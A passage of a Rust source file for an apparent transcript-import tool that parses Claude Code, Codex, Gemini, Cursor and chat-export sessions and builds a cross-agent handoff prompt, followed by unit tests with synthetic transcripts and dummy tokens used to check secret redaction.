    })
}

/// Parses an uploaded `.jsonl` or `.json` chat export (Claude Code, Antigravity, Codex, Claude Web)
/// into ALL conversations it holds: a JSON array of chats, a pretty-printed object, a Claude app
/// `conversations.json`, or one JSONL transcript.
pub fn parse_raw_transcript_payload_all(
    filename: &str,
    content: &str,
    folder_override: Option<&str>,
    source_override: Option<ExternalAgentSource>,
) -> Vec<ImportedAgentSession> {
    let target_folder = folder_override
        .filter(|s| !s.trim().is_empty())
        .unwrap_or("imported")
        .to_string();

    let inferred_source = source_override.unwrap_or_else(|| {
        let lower = filename.to_lowercase();
        if lower.contains("claude") || content.contains("\"sessionId\"") {
            ExternalAgentSource::ClaudeCode
        } else if lower.contains("antigravity") || lower.contains("transcript") {
            ExternalAgentSource::Antigravity
        } else if lower.contains("codex") || lower.contains("rollout") {
            ExternalAgentSource::CodexCli
        } else {
            ExternalAgentSource::ClaudeCode
        }
    });

    // Case 1: one JSON document (array of chats, single chat, or `{conversations:[...]}`).
    let trimmed = content.trim().trim_start_matches('\u{feff}');
    if trimmed.starts_with('[') || trimmed.starts_with('{') {
        if let Ok(val) = serde_json::from_str::<Value>(trimmed) {
            let convs: Vec<&Value> = match &val {
                Value::Array(a) => a.iter().collect(),
                Value::Object(o) => match o.get("conversations").and_then(Value::as_array) {
                    Some(a) => a.iter().collect(),
                    None => vec![&val],
                },
                _ => Vec::new(),
            };
            // Claude app export (`chat_messages`): reuse its dedicated importer.
            if convs.iter().any(|c| c.get("chat_messages").is_some()) {
                if let Ok(mut sessions) = crate::claude_export::parse_claude_export_json(trimmed) {
                    if !sessions.is_empty() {
                        if folder_override.is_some() {
                            for s in &mut sessions {
                                s.folder.clone_from(&target_folder);
                            }
                        }
                        return sessions;
                    }
                }
            }
            let sessions: Vec<ImportedAgentSession> = convs
                .into_iter()
                .filter_map(|c| {
                    raw_conversation_to_session(c, filename, inferred_source, &target_folder)
                })
                .collect();
            if !sessions.is_empty() {
                return sessions;
            }
        }
    }

    // Case 2: JSONL transcript lines. Parsed straight from memory: no temp file, so there is no
    // predictable path to race or symlink, and concurrent uploads cannot clobber each other.
    if content.len() > MAX_TRANSCRIPT_BYTES {
        return Vec::new();
    }
    let hint = Path::new(filename)
        .file_name()
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("upload.jsonl"));
    let mut parsed =
        if inferred_source == ExternalAgentSource::ClaudeCode && content.contains("\"message\"") {
            parse_claude_code_jsonl_str(&hint, content, false)
                .ok()
                .flatten()
        } else {
            parse_generic_agent_jsonl_str(&hint, content, inferred_source, &target_folder)
                .ok()
                .flatten()
        };

    if let Some(ref mut sess) = parsed {
        if folder_override.is_some() {
            sess.folder = target_folder;
        }
    }
    parsed.into_iter().collect()
}

/// Keeps both ends of a long turn. Corrections and new requests often appear at the end.
fn handoff_excerpt(text: &str, limit: usize) -> String {
    let text = text.trim();
    if text.chars().nth(limit).is_none() {
        return text.to_owned();
    }
    let head = limit / 2;
    let tail = limit - head;
    let head_end = text.char_indices().nth(head).unwrap().0;
    let tail_start = text.char_indices().rev().nth(tail - 1).unwrap().0;
    format!("{}\n[…]\n{}", &text[..head_end], &text[tail_start..])
}

/// Builds the continuation context from the latest user request, recent exchanges in order,
/// and paths observed by the source agent.
pub fn compile_handoff_capsule(
    from_source: &str,
    to_model_name: &str,
    to_effort: &str,
    turns: &[(String, String)],
    touched_files: &[String],
) -> HandoffCapsule {
    let raw_transcript_tokens: usize = turns
        .iter()
        .map(|(role, content)| estimate_tokens(role) + estimate_tokens(content))
        .sum();
    let latest_request = turns
        .iter()
        .rposition(|(role, text)| role == "user" && !text.trim().is_empty());
    let objective = latest_request
        .map(|i| handoff_excerpt(&turns[i].1, 4096))
        .unwrap_or_else(|| "Continue the current session seamlessly".to_string());

    let mut recent: Vec<_> = turns
        .iter()
        .enumerate()
        .rev()
        .filter(|(_, (_, text))| !text.trim().is_empty())
        .take(8)
        .collect();
    recent.reverse();
    if let Some((i, turn)) = turns
        .iter()
        .enumerate()
        .find(|(_, (role, text))| role == "user" && !text.trim().is_empty())
    {
        if recent.first().is_some_and(|(first, _)| i < *first) {
            recent.insert(0, (i, turn));
        }
    }
    let mut context = Vec::with_capacity(recent.len());
    let mut key_decisions = Vec::new();
    for (i, (role, content)) in recent {
        let text = if Some(i) == latest_request {
            "(latest user request shown above)".to_owned()
        } else {
            handoff_excerpt(content, 320)
        };
        if role == "assistant" {
            key_decisions.push(text.clone());
        }
        context.push(format!("{role}: {text}"));
    }

    // Preserve complete paths up to the prompt budget. A clipped file name could name
    // an entirely different file. Deduplicate paths shared by imported tools and local diffs.
    let mut seen = HashSet::new();
    let mut included_files = Vec::new();
    let mut remaining_bytes = 4096usize;
    for path in touched_files {
        if !path.is_empty() && seen.insert(path) && path.len() + 2 <= remaining_bytes {
            remaining_bytes -= path.len() + 2;
            included_files.push(path.clone());
        }
    }

    let files_list = if seen.is_empty() {
        "No files recorded".to_string()
    } else {
        let mut files = included_files.join(", ");
        let omitted = seen.len() - included_files.len();
        if omitted > 0 {
            files.push_str(&format!(" ({omitted} additional paths omitted)"));
        }
        files
    };

    let system_handoff_prompt = format!(
        "[MIRK CROSS-AGENT STATE CAPSULE]\n\
         Source Agent : {from_source}\n\
         Target Model : {to_model_name} (Effort: {to_effort})\n\
         Latest user request: {objective}\n\
         Conversation (chronological):\n{}\n\
         Touched Files: {files_list}\n\
         Instruction  : Use this conversation summary as context and check the current state before continuing.",
        context.join("\n")
    );

    let capsule_tokens = estimate_tokens(&system_handoff_prompt);
    let saved = raw_transcript_tokens.saturating_sub(capsule_tokens);
    let saved_tokens_pct = 100.0 * saved as f64 / raw_transcript_tokens.max(1) as f64;

    HandoffCapsule {
        from_source: from_source.to_string(),
        to_model_name: to_model_name.to_string(),
        to_effort: to_effort.to_string(),
        objective,
        key_decisions,
        touched_files: included_files,
        raw_transcript_tokens,
        capsule_tokens,
        saved_tokens_pct,
        system_handoff_prompt,
    }
}

fn decode_claude_project_slug(slug: &str) -> String {
    slug.trim_matches('-')
        .rsplit('-')
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("claude-project")
        .to_string()
}

fn collect_jsonl_files(dir: &Path, depth: usize, max_depth: usize, out: &mut Vec<PathBuf>) {
    if depth > max_depth || !dir.exists() {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.filter_map(|e| e.ok()) {
        let p = entry.path();
        if p.is_dir() {
            collect_jsonl_files(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("jsonl") {
            out.push(p);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_claude_code_jsonl_with_subagents_and_redacts_secrets() {
        let tmp = std::env::temp_dir().join(format!("mirk-cc-test-{}", std::process::id()));
        let proj_dir = tmp.join("-Users-dev-devsly-platform");
        let sub_dir = proj_dir.join("sess-cc-99").join("subagents");
        std::fs::create_dir_all(&sub_dir).unwrap();

        std::fs::write(sub_dir.join("agent-1.jsonl"), "{\"type\":\"assistant\"}\n").unwrap();

        let jsonl = concat!(
            r#"{"type":"user","sessionId":"sess-cc-99","cwd":"/Users/dev/devsly-platform","message":{"role":"user","content":"Webhook imza doğrulamasını ekle key sk-ant-1234567890abcdef"}}"#,
            "\n",
            r#"{"type":"assistant","sessionId":"sess-cc-99","message":{"model":"claude-sonnet-5-5","content":[{"type":"text","text":"HMAC-SHA256 imza doğrulayıcısı eklendi ama kota sınırına yaklaşıldı."},{"type":"tool_use","name":"Edit","input":{"file_path":"app/Http/Middleware/VerifyWebhook.php"}}]}}"#,
            "\n"
        );
        let main_file = proj_dir.join("sess-cc-99.jsonl");
        std::fs::write(&main_file, jsonl).unwrap();

        let imported = parse_claude_code_jsonl_file(&main_file)
            .unwrap()
            .expect("Expected parsed Claude Code session");
        assert_eq!(imported.source, ExternalAgentSource::ClaudeCode);
        assert_eq!(imported.folder, "devsly-platform");
        assert_eq!(imported.subagent_count, 1);
        assert_eq!(
            imported.resume_cmd.as_deref(),
            Some("claude --resume sess-cc-99")
        );
        assert!(imported.turns[0].content.contains("[REDACTED_SECRET]"));
        assert!(!imported.turns[0]
            .content
            .contains("sk-ant-1234567890abcdef"));
        assert_eq!(
            imported.touched_files,
            vec!["app/Http/Middleware/VerifyWebhook.php".to_string()]
        );

        let _ = std::fs::remove_dir_all(&tmp);
    }

    fn tmp_dir(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "mirk-imp-{tag}-{}-{}",
            std::process::id(),
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    fn set_mtime(path: &Path, secs_after_epoch: u64) {
        let f = std::fs::OpenOptions::new().write(true).open(path).unwrap();
        f.set_modified(std::time::UNIX_EPOCH + std::time::Duration::from_secs(secs_after_epoch))
            .unwrap();
    }

    // R3: 60 sessions + 60 sub-agent files: the newest N sessions must all come through, the
    // limit applies AFTER filtering sub-agent files and sorting by modification time.
    #[test]
    fn scan_sorts_by_mtime_and_filters_before_limit() {
        let root = tmp_dir("r3");
        let proj = root.join("-home-u-app");
        for i in 0..60u64 {
            let id = format!("{i:08x}-0000-4000-8000-000000000000");
            let main = proj.join(format!("{id}.jsonl"));
            std::fs::create_dir_all(proj.join(&id).join("subagents")).unwrap();
            std::fs::write(
                &main,
                format!(
                    "{{\"type\":\"user\",\"uuid\":\"u{i}\",\"sessionId\":\"{id}\",\"message\":{{\"role\":\"user\",\"content\":\"prompt {i}\"}}}}\n"
                ),
            )
            .unwrap();
            set_mtime(&main, 1_700_000_000 + i * 100);
            // Sub-agent file, newer than every main file: used to eat the 50-file quota.
            let sub = proj
                .join(&id)
                .join("subagents")
                .join(format!("agent-{i}.jsonl"));
            std::fs::write(
                &sub,
                "{\"type\":\"user\",\"isSidechain\":true,\"message\":{\"content\":\"sub\"}}\n",
            )
            .unwrap();
            set_mtime(&sub, 1_800_000_000 + i);
        }
        let (sessions, report) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            20,
        );
        assert_eq!(sessions.len(), 20);
        assert_eq!(report.skipped_subagent_files, 60);
        assert_eq!(report.truncated_by_limit, 40);
        let mut prompts: Vec<String> = sessions
            .iter()
            .map(|s| s.turns[0].content.clone())
            .collect();
        prompts.sort();
        let mut expected: Vec<String> = (40..60).map(|i| format!("prompt {i}")).collect();
        expected.sort();
        assert_eq!(prompts, expected, "the 20 most recent sessions");
        // Unlimited: everything.
        let (all, rep) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            1000,
        );
        assert_eq!(all.len(), 60);
        assert_eq!(rep.truncated_by_limit, 0);
        let _ = std::fs::remove_dir_all(&root);
    }

    // R2: meta rows, sidechain, slash-command plumbing, compaction summary, a response split over
    // rows with one message.id, thinking blocks and a truncated last line.
    #[test]
    fn claude_code_skips_meta_sidechain_and_merges_message_id() {
        let jsonl = [
            r#"{"type":"summary","summary":"Old summary","leafUuid":"x"}"#,
            r#"{"type":"user","uuid":"u0","parentUuid":null,"sessionId":"s-r2","cwd":"/home/u/app","isMeta":true,"message":{"role":"user","content":"Caveat: The messages below were generated by the user while running local commands. DO NOT respond."}}"#,
            r#"{"type":"user","uuid":"u0b","parentUuid":"u0","sessionId":"s-r2","message":{"role":"user","content":"<command-name>/clear</command-name>"}}"#,
            r#"{"type":"user","uuid":"u1","parentUuid":"u0b","sessionId":"s-r2","timestamp":"2026-05-01T10:00:00.000Z","message":{"role":"user","content":"Fix the login bug"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","sessionId":"s-r2","timestamp":"2026-05-01T10:00:02.000Z","message":{"id":"msg_1","role":"assistant","model":"claude-x","content":[{"type":"thinking","thinking":"hmm"}]}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"a1","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"text","text":"Looking at auth.rs"}]}}"#,
            r#"{"type":"assistant","uuid":"a3","parentUuid":"a2","sessionId":"s-r2","message":{"id":"msg_1","role":"assistant","content":[{"type":"tool_use","name":"Read","input":{"file_path":"src/auth.rs"}}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a3","sessionId":"s-r2","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t","content":"fn login(){}"}]}}"#,
            r#"{"type":"assistant","uuid":"sc1","parentUuid":"u2","isSidechain":true,"sessionId":"s-r2","message":{"id":"msg_sc","role":"assistant","content":[{"type":"text","text":"SIDECHAIN subagent chatter"}]}}"#,
            r#"{"type":"user","uuid":"cs","parentUuid":"u2","isCompactSummary":true,"sessionId":"s-r2","message":{"role":"user","content":"This session is being continued from a previous conversation..."}}"#,
            r#"{"type":"assistant","uuid":"a4","parentUuid":"u2","sessionId":"s-r2","message":{"id":"msg_2","role":"assistant","content":[{"type":"text","text":"Fixed."}]}}"#,
            r#"{"type":"ai-title","aiTitle":"Fix login bug","sessionId":"s-r2"}"#,
            r#"{"type":"user","uuid":"u3","parentUuid":"a4","sessionId":"s-r2","message":{"role":"user","content":"trunc"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("s-r2.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        let shown: Vec<(String, String)> = s
            .turns
            .iter()
            .map(|t| (t.role.clone(), t.content.clone()))
            .collect();
        assert_eq!(
            shown,
            vec![
                ("user".to_string(), "Fix the login bug".to_string()),
                ("assistant".to_string(), "Looking at auth.rs".to_string()),
                ("assistant".to_string(), "Fixed.".to_string()),
            ]
        );
        assert_eq!(s.turns[1].tool_actions, vec!["Read".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("cc:msg_1"));
        assert_eq!(s.title, "Fix login bug", "ai-title beats the first prompt");
        assert_eq!(s.bad_lines, 1);
        assert_eq!(s.working_dir.as_deref(), Some("/home/u/app"));
        assert_eq!(s.touched_files, vec!["src/auth.rs".to_string()]);
    }

    #[test]
    fn claude_code_title_falls_back_to_first_real_prompt_not_plumbing() {
        let jsonl = [
            r#"{"type":"user","uuid":"u0","isMeta":true,"message":{"content":"Caveat: The messages below were generated by the user while running local commands."}}"#,
            r#"{"type":"user","uuid":"u1","message":{"content":"Add rate limiting"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("x.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        assert_eq!(s.title, "Add rate limiting");
        assert_eq!(s.turns.len(), 1);
    }

    #[test]
    fn claude_code_follows_parent_uuid_active_branch() {
        // u1 -> a1 -> u2(old prompt) -> a2(old answer); the user rewound and edited: u1 -> a1 -> u2b -> a2b
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"first"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"answer one"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":"a1","message":{"content":"old second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2","parentUuid":"u2","message":{"id":"m2","content":[{"type":"text","text":"old answer"}]}}"#,
            r#"{"type":"user","uuid":"u2b","parentUuid":"a1","message":{"content":"edited second prompt"}}"#,
            r#"{"type":"assistant","uuid":"a2b","parentUuid":"u2b","message":{"id":"m3","content":[{"type":"text","text":"new answer"}]}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("b.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        let texts: Vec<&str> = s.turns.iter().map(|t| t.content.as_str()).collect();
        assert_eq!(
            texts,
            ["first", "answer one", "edited second prompt", "new answer"]
        );
    }

    #[test]
    fn claude_code_keeps_history_before_a_compaction_break() {
        // The first row after a compaction has parentUuid null: older rows are disconnected from
        // the active chain and must stay.
        let jsonl = [
            r#"{"type":"user","uuid":"u1","parentUuid":null,"message":{"content":"before compaction"}}"#,
            r#"{"type":"assistant","uuid":"a1","parentUuid":"u1","message":{"id":"m1","content":[{"type":"text","text":"ok"}]}}"#,
            r#"{"type":"user","uuid":"u2","parentUuid":null,"message":{"content":"after compaction"}}"#,
        ]
        .join("\n");
        let s = parse_claude_code_jsonl_str(Path::new("c.jsonl"), &jsonl, false)
            .unwrap()
            .unwrap();
        assert_eq!(s.turns.len(), 3);
    }

    // R4: the file name (a UUID) is the session id even if rows inside carry another sessionId.
    #[test]
    fn claude_code_session_id_comes_from_uuid_file_name() {
        let root = tmp_dir("r4");
        let proj = root.join("-home-u-app");
        std::fs::create_dir_all(&proj).unwrap();
        let id = "11111111-2222-4333-8444-555555555555";
        let f = proj.join(format!("{id}.jsonl"));
        std::fs::write(
            &f,
            r#"{"type":"user","uuid":"u1","sessionId":"99999999-2222-4333-8444-555555555555","message":{"content":"hi"}}"#,
        )
        .unwrap();
        let s = parse_claude_code_jsonl_file(&f).unwrap().unwrap();
        assert_eq!(s.external_session_id, id);
        assert_eq!(
            s.resume_cmd.as_deref(),
            Some(format!("claude --resume {id}").as_str())
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    // R5: legacy Codex rollouts of the same day must not collapse into one thread id, and the
    // user_instructions preamble must not become the title.
    #[test]
    fn codex_filters_user_instructions_and_legacy_uses_first_line_id() {
        let new_fmt = [
            r#"{"timestamp":"2026-05-07T10:00:00Z","type":"session_meta","payload":{"id":"cdx-new-1","cwd":"/w/proj"}}"#,
            r#"{"timestamp":"2026-05-07T10:00:01Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<user_instructions>\nAGENTS.md contents</user_instructions>"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:02Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"<environment_context>cwd</environment_context>"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:03Z","type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text":"Refactor the parser"}]}}"#,
            r#"{"timestamp":"2026-05-07T10:00:09Z","type":"response_item","payload":{"type":"message","role":"assistant","content":[{"type":"output_text","text":"Done."}]}}"#,
        ]
        .join("\n");
        let s = parse_generic_agent_jsonl_str(
            Path::new("rollout-2026-05-07T10-00-00-x.jsonl"),
            &new_fmt,
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_eq!(s.title, "Refactor the parser");
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.external_session_id, "cdx-new-1");

        let legacy = |id: &str| {
            [
                format!(r#"{{"id":"{id}","timestamp":"2025-05-07T10:00:00.000Z","instructions":null}}"#),
                r#"{"type":"message","role":"user","content":[{"type":"input_text","text":"hello legacy"}]}"#.to_string(),
            ]
            .join("\n")
        };
        let a = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T10-11-22-aaaa.jsonl"),
            &legacy("legacy-a"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        let b = parse_generic_agent_jsonl_str(
            Path::new("rollout-2025-05-07T17-33-44-bbbb.jsonl"),
            &legacy("legacy-b"),
            ExternalAgentSource::CodexCli,
            "codex-workspace",
        )
        .unwrap()
        .unwrap();
        assert_ne!(a.external_session_id, b.external_session_id);
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        // No per-line time in old rollouts: the session start is used.
        assert_eq!(
            a.turns[0].timestamp.as_deref(),
            Some("2025-05-07T10:00:00.000Z")
        );
    }

    #[test]
    fn thread_ids_do_not_collide_on_long_common_prefixes() {
        let mk = |id: &str| ImportedAgentSession {
            source: ExternalAgentSource::CodexCli,
            external_session_id: id.to_string(),
            folder: "f".into(),
            working_dir: None,
            title: "t".into(),
            resume_cmd: None,
            subagent_count: 0,
            touched_files: vec![],
            turns: vec![],
            transcript_path: String::new(),
            bad_lines: 0,
        };
        let a = mk("rollout-2025-05-07T10-11-22-aaaa");
        let b = mk("rollout-2025-05-07T17-33-44-bbbb");
        assert_ne!(a.stable_thread_id(), b.stable_thread_id());
        assert_eq!(a.stable_thread_id(), a.stable_thread_id());
    }

    #[test]
    fn mirk_context_prompt_runs_are_not_imported_as_codex_sessions() {
        let jsonl = format!(
            "{}\n{}",
            r#"{"type":"session_meta","payload":{"id":"mirk-run-1"}}"#,
            serde_json::json!({"type":"response_item","payload":{"type":"message","role":"user","content":[{"type":"input_text","text": format!("{MIRK_CONTEXT_PROMPT_MARKER}\n\n[user]: hi")}]}})
        );
        assert!(parse_generic_agent_jsonl_str(
            Path::new("r.jsonl"),
            &jsonl,
            ExternalAgentSource::CodexCli,
            "codex-workspace"
        )
        .unwrap()
        .is_none());
    }

    // R6: several chats in one file, pretty-printed JSON, block content, roles.
    #[test]
    fn raw_payload_imports_all_conversations_and_pretty_json() {
        let arr = r#"[
          {"id":"c1","title":"One","messages":[{"role":"user","content":"q1"},{"role":"system","content":"sys"},{"role":"assistant","content":[{"type":"text","text":"a1"}]}]},
          {"id":"c2","title":"Two","messages":[{"role":"user","content":"q2"}]},
          {"id":"c3","title":"Three","messages":[{"role":"tool","content":"x"},{"role":"user","content":"q3"}]}
        ]"#;
        let all = parse_raw_transcript_payload_all(
            "chats.json",
            arr,
            None,
            Some(ExternalAgentSource::ClaudeApp),
        );
        assert_eq!(all.len(), 3);
        assert_eq!(
            all[0].turns.len(),
            2,
            "system row dropped, block content kept"
        );
        assert_eq!(all[0].turns[1].content, "a1");
        assert_eq!(all[2].turns.len(), 1, "tool row dropped");
        let ids: BTreeSet<&str> = all.iter().map(|s| s.external_session_id.as_str()).collect();
        assert_eq!(ids.len(), 3);

        let pretty = "{\n  \"title\": \"P\",\n  \"messages\": [\n    {\"role\": \"user\", \"content\": \"hello\"}\n  ]\n}";
        let one = parse_raw_transcript_payload_all("pretty.json", pretty, None, None);
        assert_eq!(one.len(), 1);
        assert_eq!(one[0].title, "P");

        // Same id across uploads of a grown chat: the stable native id is kept.
        let a = parse_raw_transcript_payload_all("conversations-2026-11.json", arr, None, None);
        let b = parse_raw_transcript_payload_all("conversations-2026-12.json", arr, None, None);
        assert_eq!(a[0].external_session_id, b[0].external_session_id);
    }

    #[test]
    fn raw_payload_without_native_ids_gets_distinct_ids() {
        let mk = |q: &str| format!(r#"[{{"messages":[{{"role":"user","content":"{q}"}}]}}]"#);
        let a = parse_raw_transcript_payload_all("conversations-.json", &mk("alpha"), None, None);
        let b = parse_raw_transcript_payload_all("conversations-.json", &mk("beta"), None, None);
        assert_ne!(a[0].external_session_id, b[0].external_session_id);
        assert_ne!(a[0].stable_thread_id(), b[0].stable_thread_id());
    }

    #[test]
    fn missing_keys_are_content_derived_and_stable() {
        let mut s = parse_raw_transcript_payload_all(
            "x.json",
            r#"{"messages":[{"role":"user","content":"same"},{"role":"user","content":"same"}]}"#,
            None,
            None,
        )
        .remove(0);
        s.assign_missing_keys();
        let k0 = s.turns[0].key.clone().unwrap();
        let k1 = s.turns[1].key.clone().unwrap();
        assert_ne!(k0, k1, "identical turns get distinct keys");
        let mut again = s.clone();
        again.turns.iter_mut().for_each(|t| t.key = None);
        again.assign_missing_keys();
        assert_eq!(again.turns[0].key.as_deref(), Some(k0.as_str()));
    }

    #[test]
    fn gemini_tool_only_messages_fold_into_the_answer() {
        let dir = tmp_dir("gem");
        let f = dir.join("session-1.json");
        std::fs::write(
            &f,
            r#"{"sessionId":"g-1","startTime":"2026-02-01T00:00:00Z","messages":[
                {"id":"m1","type":"user","content":"list files","timestamp":"2026-02-01T00:00:01Z"},
                {"id":"m2","type":"gemini","content":"","toolCalls":[{"name":"ls"}]},
                {"id":"m3","type":"gemini","content":"Here they are","timestamp":"2026-02-01T00:00:05Z"}]}"#,
        )
        .unwrap();
        let s = parse_gemini_cli_json_file(&f).unwrap();
        assert_eq!(s.turns.len(), 2);
        assert_eq!(s.turns[1].tool_actions, vec!["ls".to_string()]);
        assert_eq!(s.turns[1].key.as_deref(), Some("gm:m3"));
        assert_eq!(
            s.turns[1].timestamp.as_deref(),
            Some("2026-02-01T00:00:05Z")
        );
        assert_eq!(s.folder, "Gemini CLI");
        let _ = std::fs::remove_dir_all(&dir);
    }

    // R9 (shape only; real Cursor files not available): chat tabs yield both roles.
    #[test]
    fn ide_chatdata_tabs_import_assistant_bubbles() {
        let dir = tmp_dir("ide");
        let ws = dir.join("abcdef0123456789");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::write(
            ws.join("workspace.json"),
            r#"{"folder":"file:///home/u/my%20proj"}"#,
        )
        .unwrap();
        let db = ws.join("state.vscdb");
        {
            let conn = rusqlite::Connection::open(&db).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT UNIQUE ON CONFLICT REPLACE, value BLOB)",
                [],
            )
            .unwrap();
            let chat = serde_json::json!({"tabs":[{"tabId":"t-1","chatTitle":"Refactor","bubbles":[
                {"type":"user","text":"question"},{"type":"ai","rawText":"answer"}]}]});
            conn.execute(
                "INSERT INTO ItemTable VALUES ('workbench.panel.aichat.view.aichat.chatdata', ?1)",
                [chat.to_string()],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"p1"},{"text":"p2"}]"#],
            )
            .unwrap();
        }
        let sessions = parse_ide_vscdb_sessions(&db, ExternalAgentSource::CursorIde);
        assert_eq!(sessions.len(), 2);
        let chat = sessions.iter().find(|s| s.title == "Refactor").unwrap();
        let roles: Vec<&str> = chat.turns.iter().map(|t| t.role.as_str()).collect();
        assert_eq!(roles, ["user", "assistant"]);
        assert_eq!(chat.working_dir.as_deref(), Some("/home/u/my proj"));
        let prompts = sessions.iter().find(|s| s.title == "p1").unwrap();
        assert_eq!(prompts.turns.len(), 2, "no 16-prompt cap, no key shadowing");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn timestamps_normalise_to_utc_rfc3339() {
        assert_eq!(
            normalize_timestamp("2026-05-01T12:00:00.000+02:00").as_deref(),
            Some("2026-05-01T10:00:00+00:00")
        );
        assert!(normalize_timestamp("yesterday").is_none());
    }

    #[test]
    fn compiles_compact_cross_agent_handoff_capsule() {
        let long_discussion = "Mimari analiz ve veritabanı indeks optimizasyonu ".repeat(40);
        let turns = vec![
            (
                "user".to_string(),
                "Antigravity ile başladığımız WebSocket köprüsünü tamamla".to_string(),
            ),
            ("assistant".to_string(), long_discussion),
        ];
        let capsule = compile_handoff_capsule(
            "Antigravity",
            "GPT-6.2 Sol",
            "High",
            &turns,
            &["crates/mirk-bridge/src/tunnel.rs".to_string()],
        );
        assert!(capsule.capsule_tokens < capsule.raw_transcript_tokens);
        assert!(capsule.saved_tokens_pct > 50.0);
        assert!(capsule.system_handoff_prompt.contains("Antigravity"));
        assert!(capsule.system_handoff_prompt.contains("GPT-6.2 Sol"));
    }

    #[test]
    fn handoff_bounds_large_history_and_preserves_the_final_correction() {
        let mut turns = vec![("user".into(), "İlk görev".into())];
        for n in 0..100 {
            turns.push(("assistant".into(), format!("{n}: {}", "ö".repeat(500))));
        }
        turns.push((
            "user".into(),
            format!("Düzeltme: {} — son istek Türkçe.", "界".repeat(5000)),
        ));
        let files: Vec<String> = (0..250)
            .map(|i| format!("src/{i}/modül_örneği.rs"))
            .collect();
        let capsule = compile_handoff_capsule("Claude", "Gemini", "High", &turns, &files);
        assert!(capsule.objective.starts_with("Düzeltme:"));
        assert!(capsule.objective.ends_with("son istek Türkçe."));
        assert!(capsule.system_handoff_prompt.contains("İlk görev"));
        assert!(capsule
            .system_handoff_prompt
            .contains("additional paths omitted"));
        assert!(capsule.system_handoff_prompt.chars().count() < 12_000);
        for path in capsule.touched_files {
            assert!(files.contains(&path));
            assert!(capsule.system_handoff_prompt.contains(&path));
        }
    }

    #[test]
    fn reads_cursor_vscdb_readonly_and_parses_web_export_json() {
        let tmp = std::env::temp_dir().join(format!("mirk-cursor-test-{}", std::process::id()));
        std::fs::create_dir_all(&tmp).unwrap();
        let db_path = tmp.join("state.vscdb");

        {
            let conn = rusqlite::Connection::open(&db_path).unwrap();
            conn.execute(
                "CREATE TABLE ItemTable (key TEXT PRIMARY KEY, value TEXT)",
                [],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO ItemTable (key, value) VALUES ('aiService.prompts', ?1)",
                [r#"[{"text":"Cursor içinde auth middleware refactor et"}]"#],
            )
            .unwrap();
        }

        let cur = parse_cursor_vscdb_readonly(&db_path).expect("Expected Cursor session");
        assert_eq!(cur.source, ExternalAgentSource::CursorIde);
        assert!(cur.turns[0].content.contains("auth middleware"));

        let web_json = r#"[{"name":"Web Export","chat_messages":[{"sender":"human","text":"API şemasını incele"},{"sender":"assistant","text":"Şema doğrulandı."}]}]"#;
        let imp = parse_raw_transcript_payload(
            "claude-export.json",
            web_json,
            Some("devsly-platform"),
            None,
        )
        .expect("Expected parsed JSON export");
        assert_eq!(imp.folder, "devsly-platform");
        assert_eq!(imp.turns.len(), 2);

        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn redacts_well_known_token_formats() {
        let samples = [
            "sk-ant-api03-AbCdEf0123456789xyz",
            "sk-proj-Ab12Cd34Ef56Gh78Ij90",
            "ghp_0123456789abcdefABCDEF0123456789abcd",
            "github_pat_11ABCDEFG0123456789_abcdefghijklmnop",
            "glpat-Ab12Cd34Ef56Gh78Ij90",
            "xoxb-123456789012-1234567890123-AbCdEfGh",
            "npm_Ab12Cd34Ef56Gh78Ij90Kl12",
            "hf_Ab12Cd34Ef56Gh78Ij90Kl12Mn",
            "pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4",
            "sk_live_Ab12Cd34Ef56Gh78",
            "AIzaSyA1b2C3d4E5f6G7h8I9j0KlMnOpQrStUv",
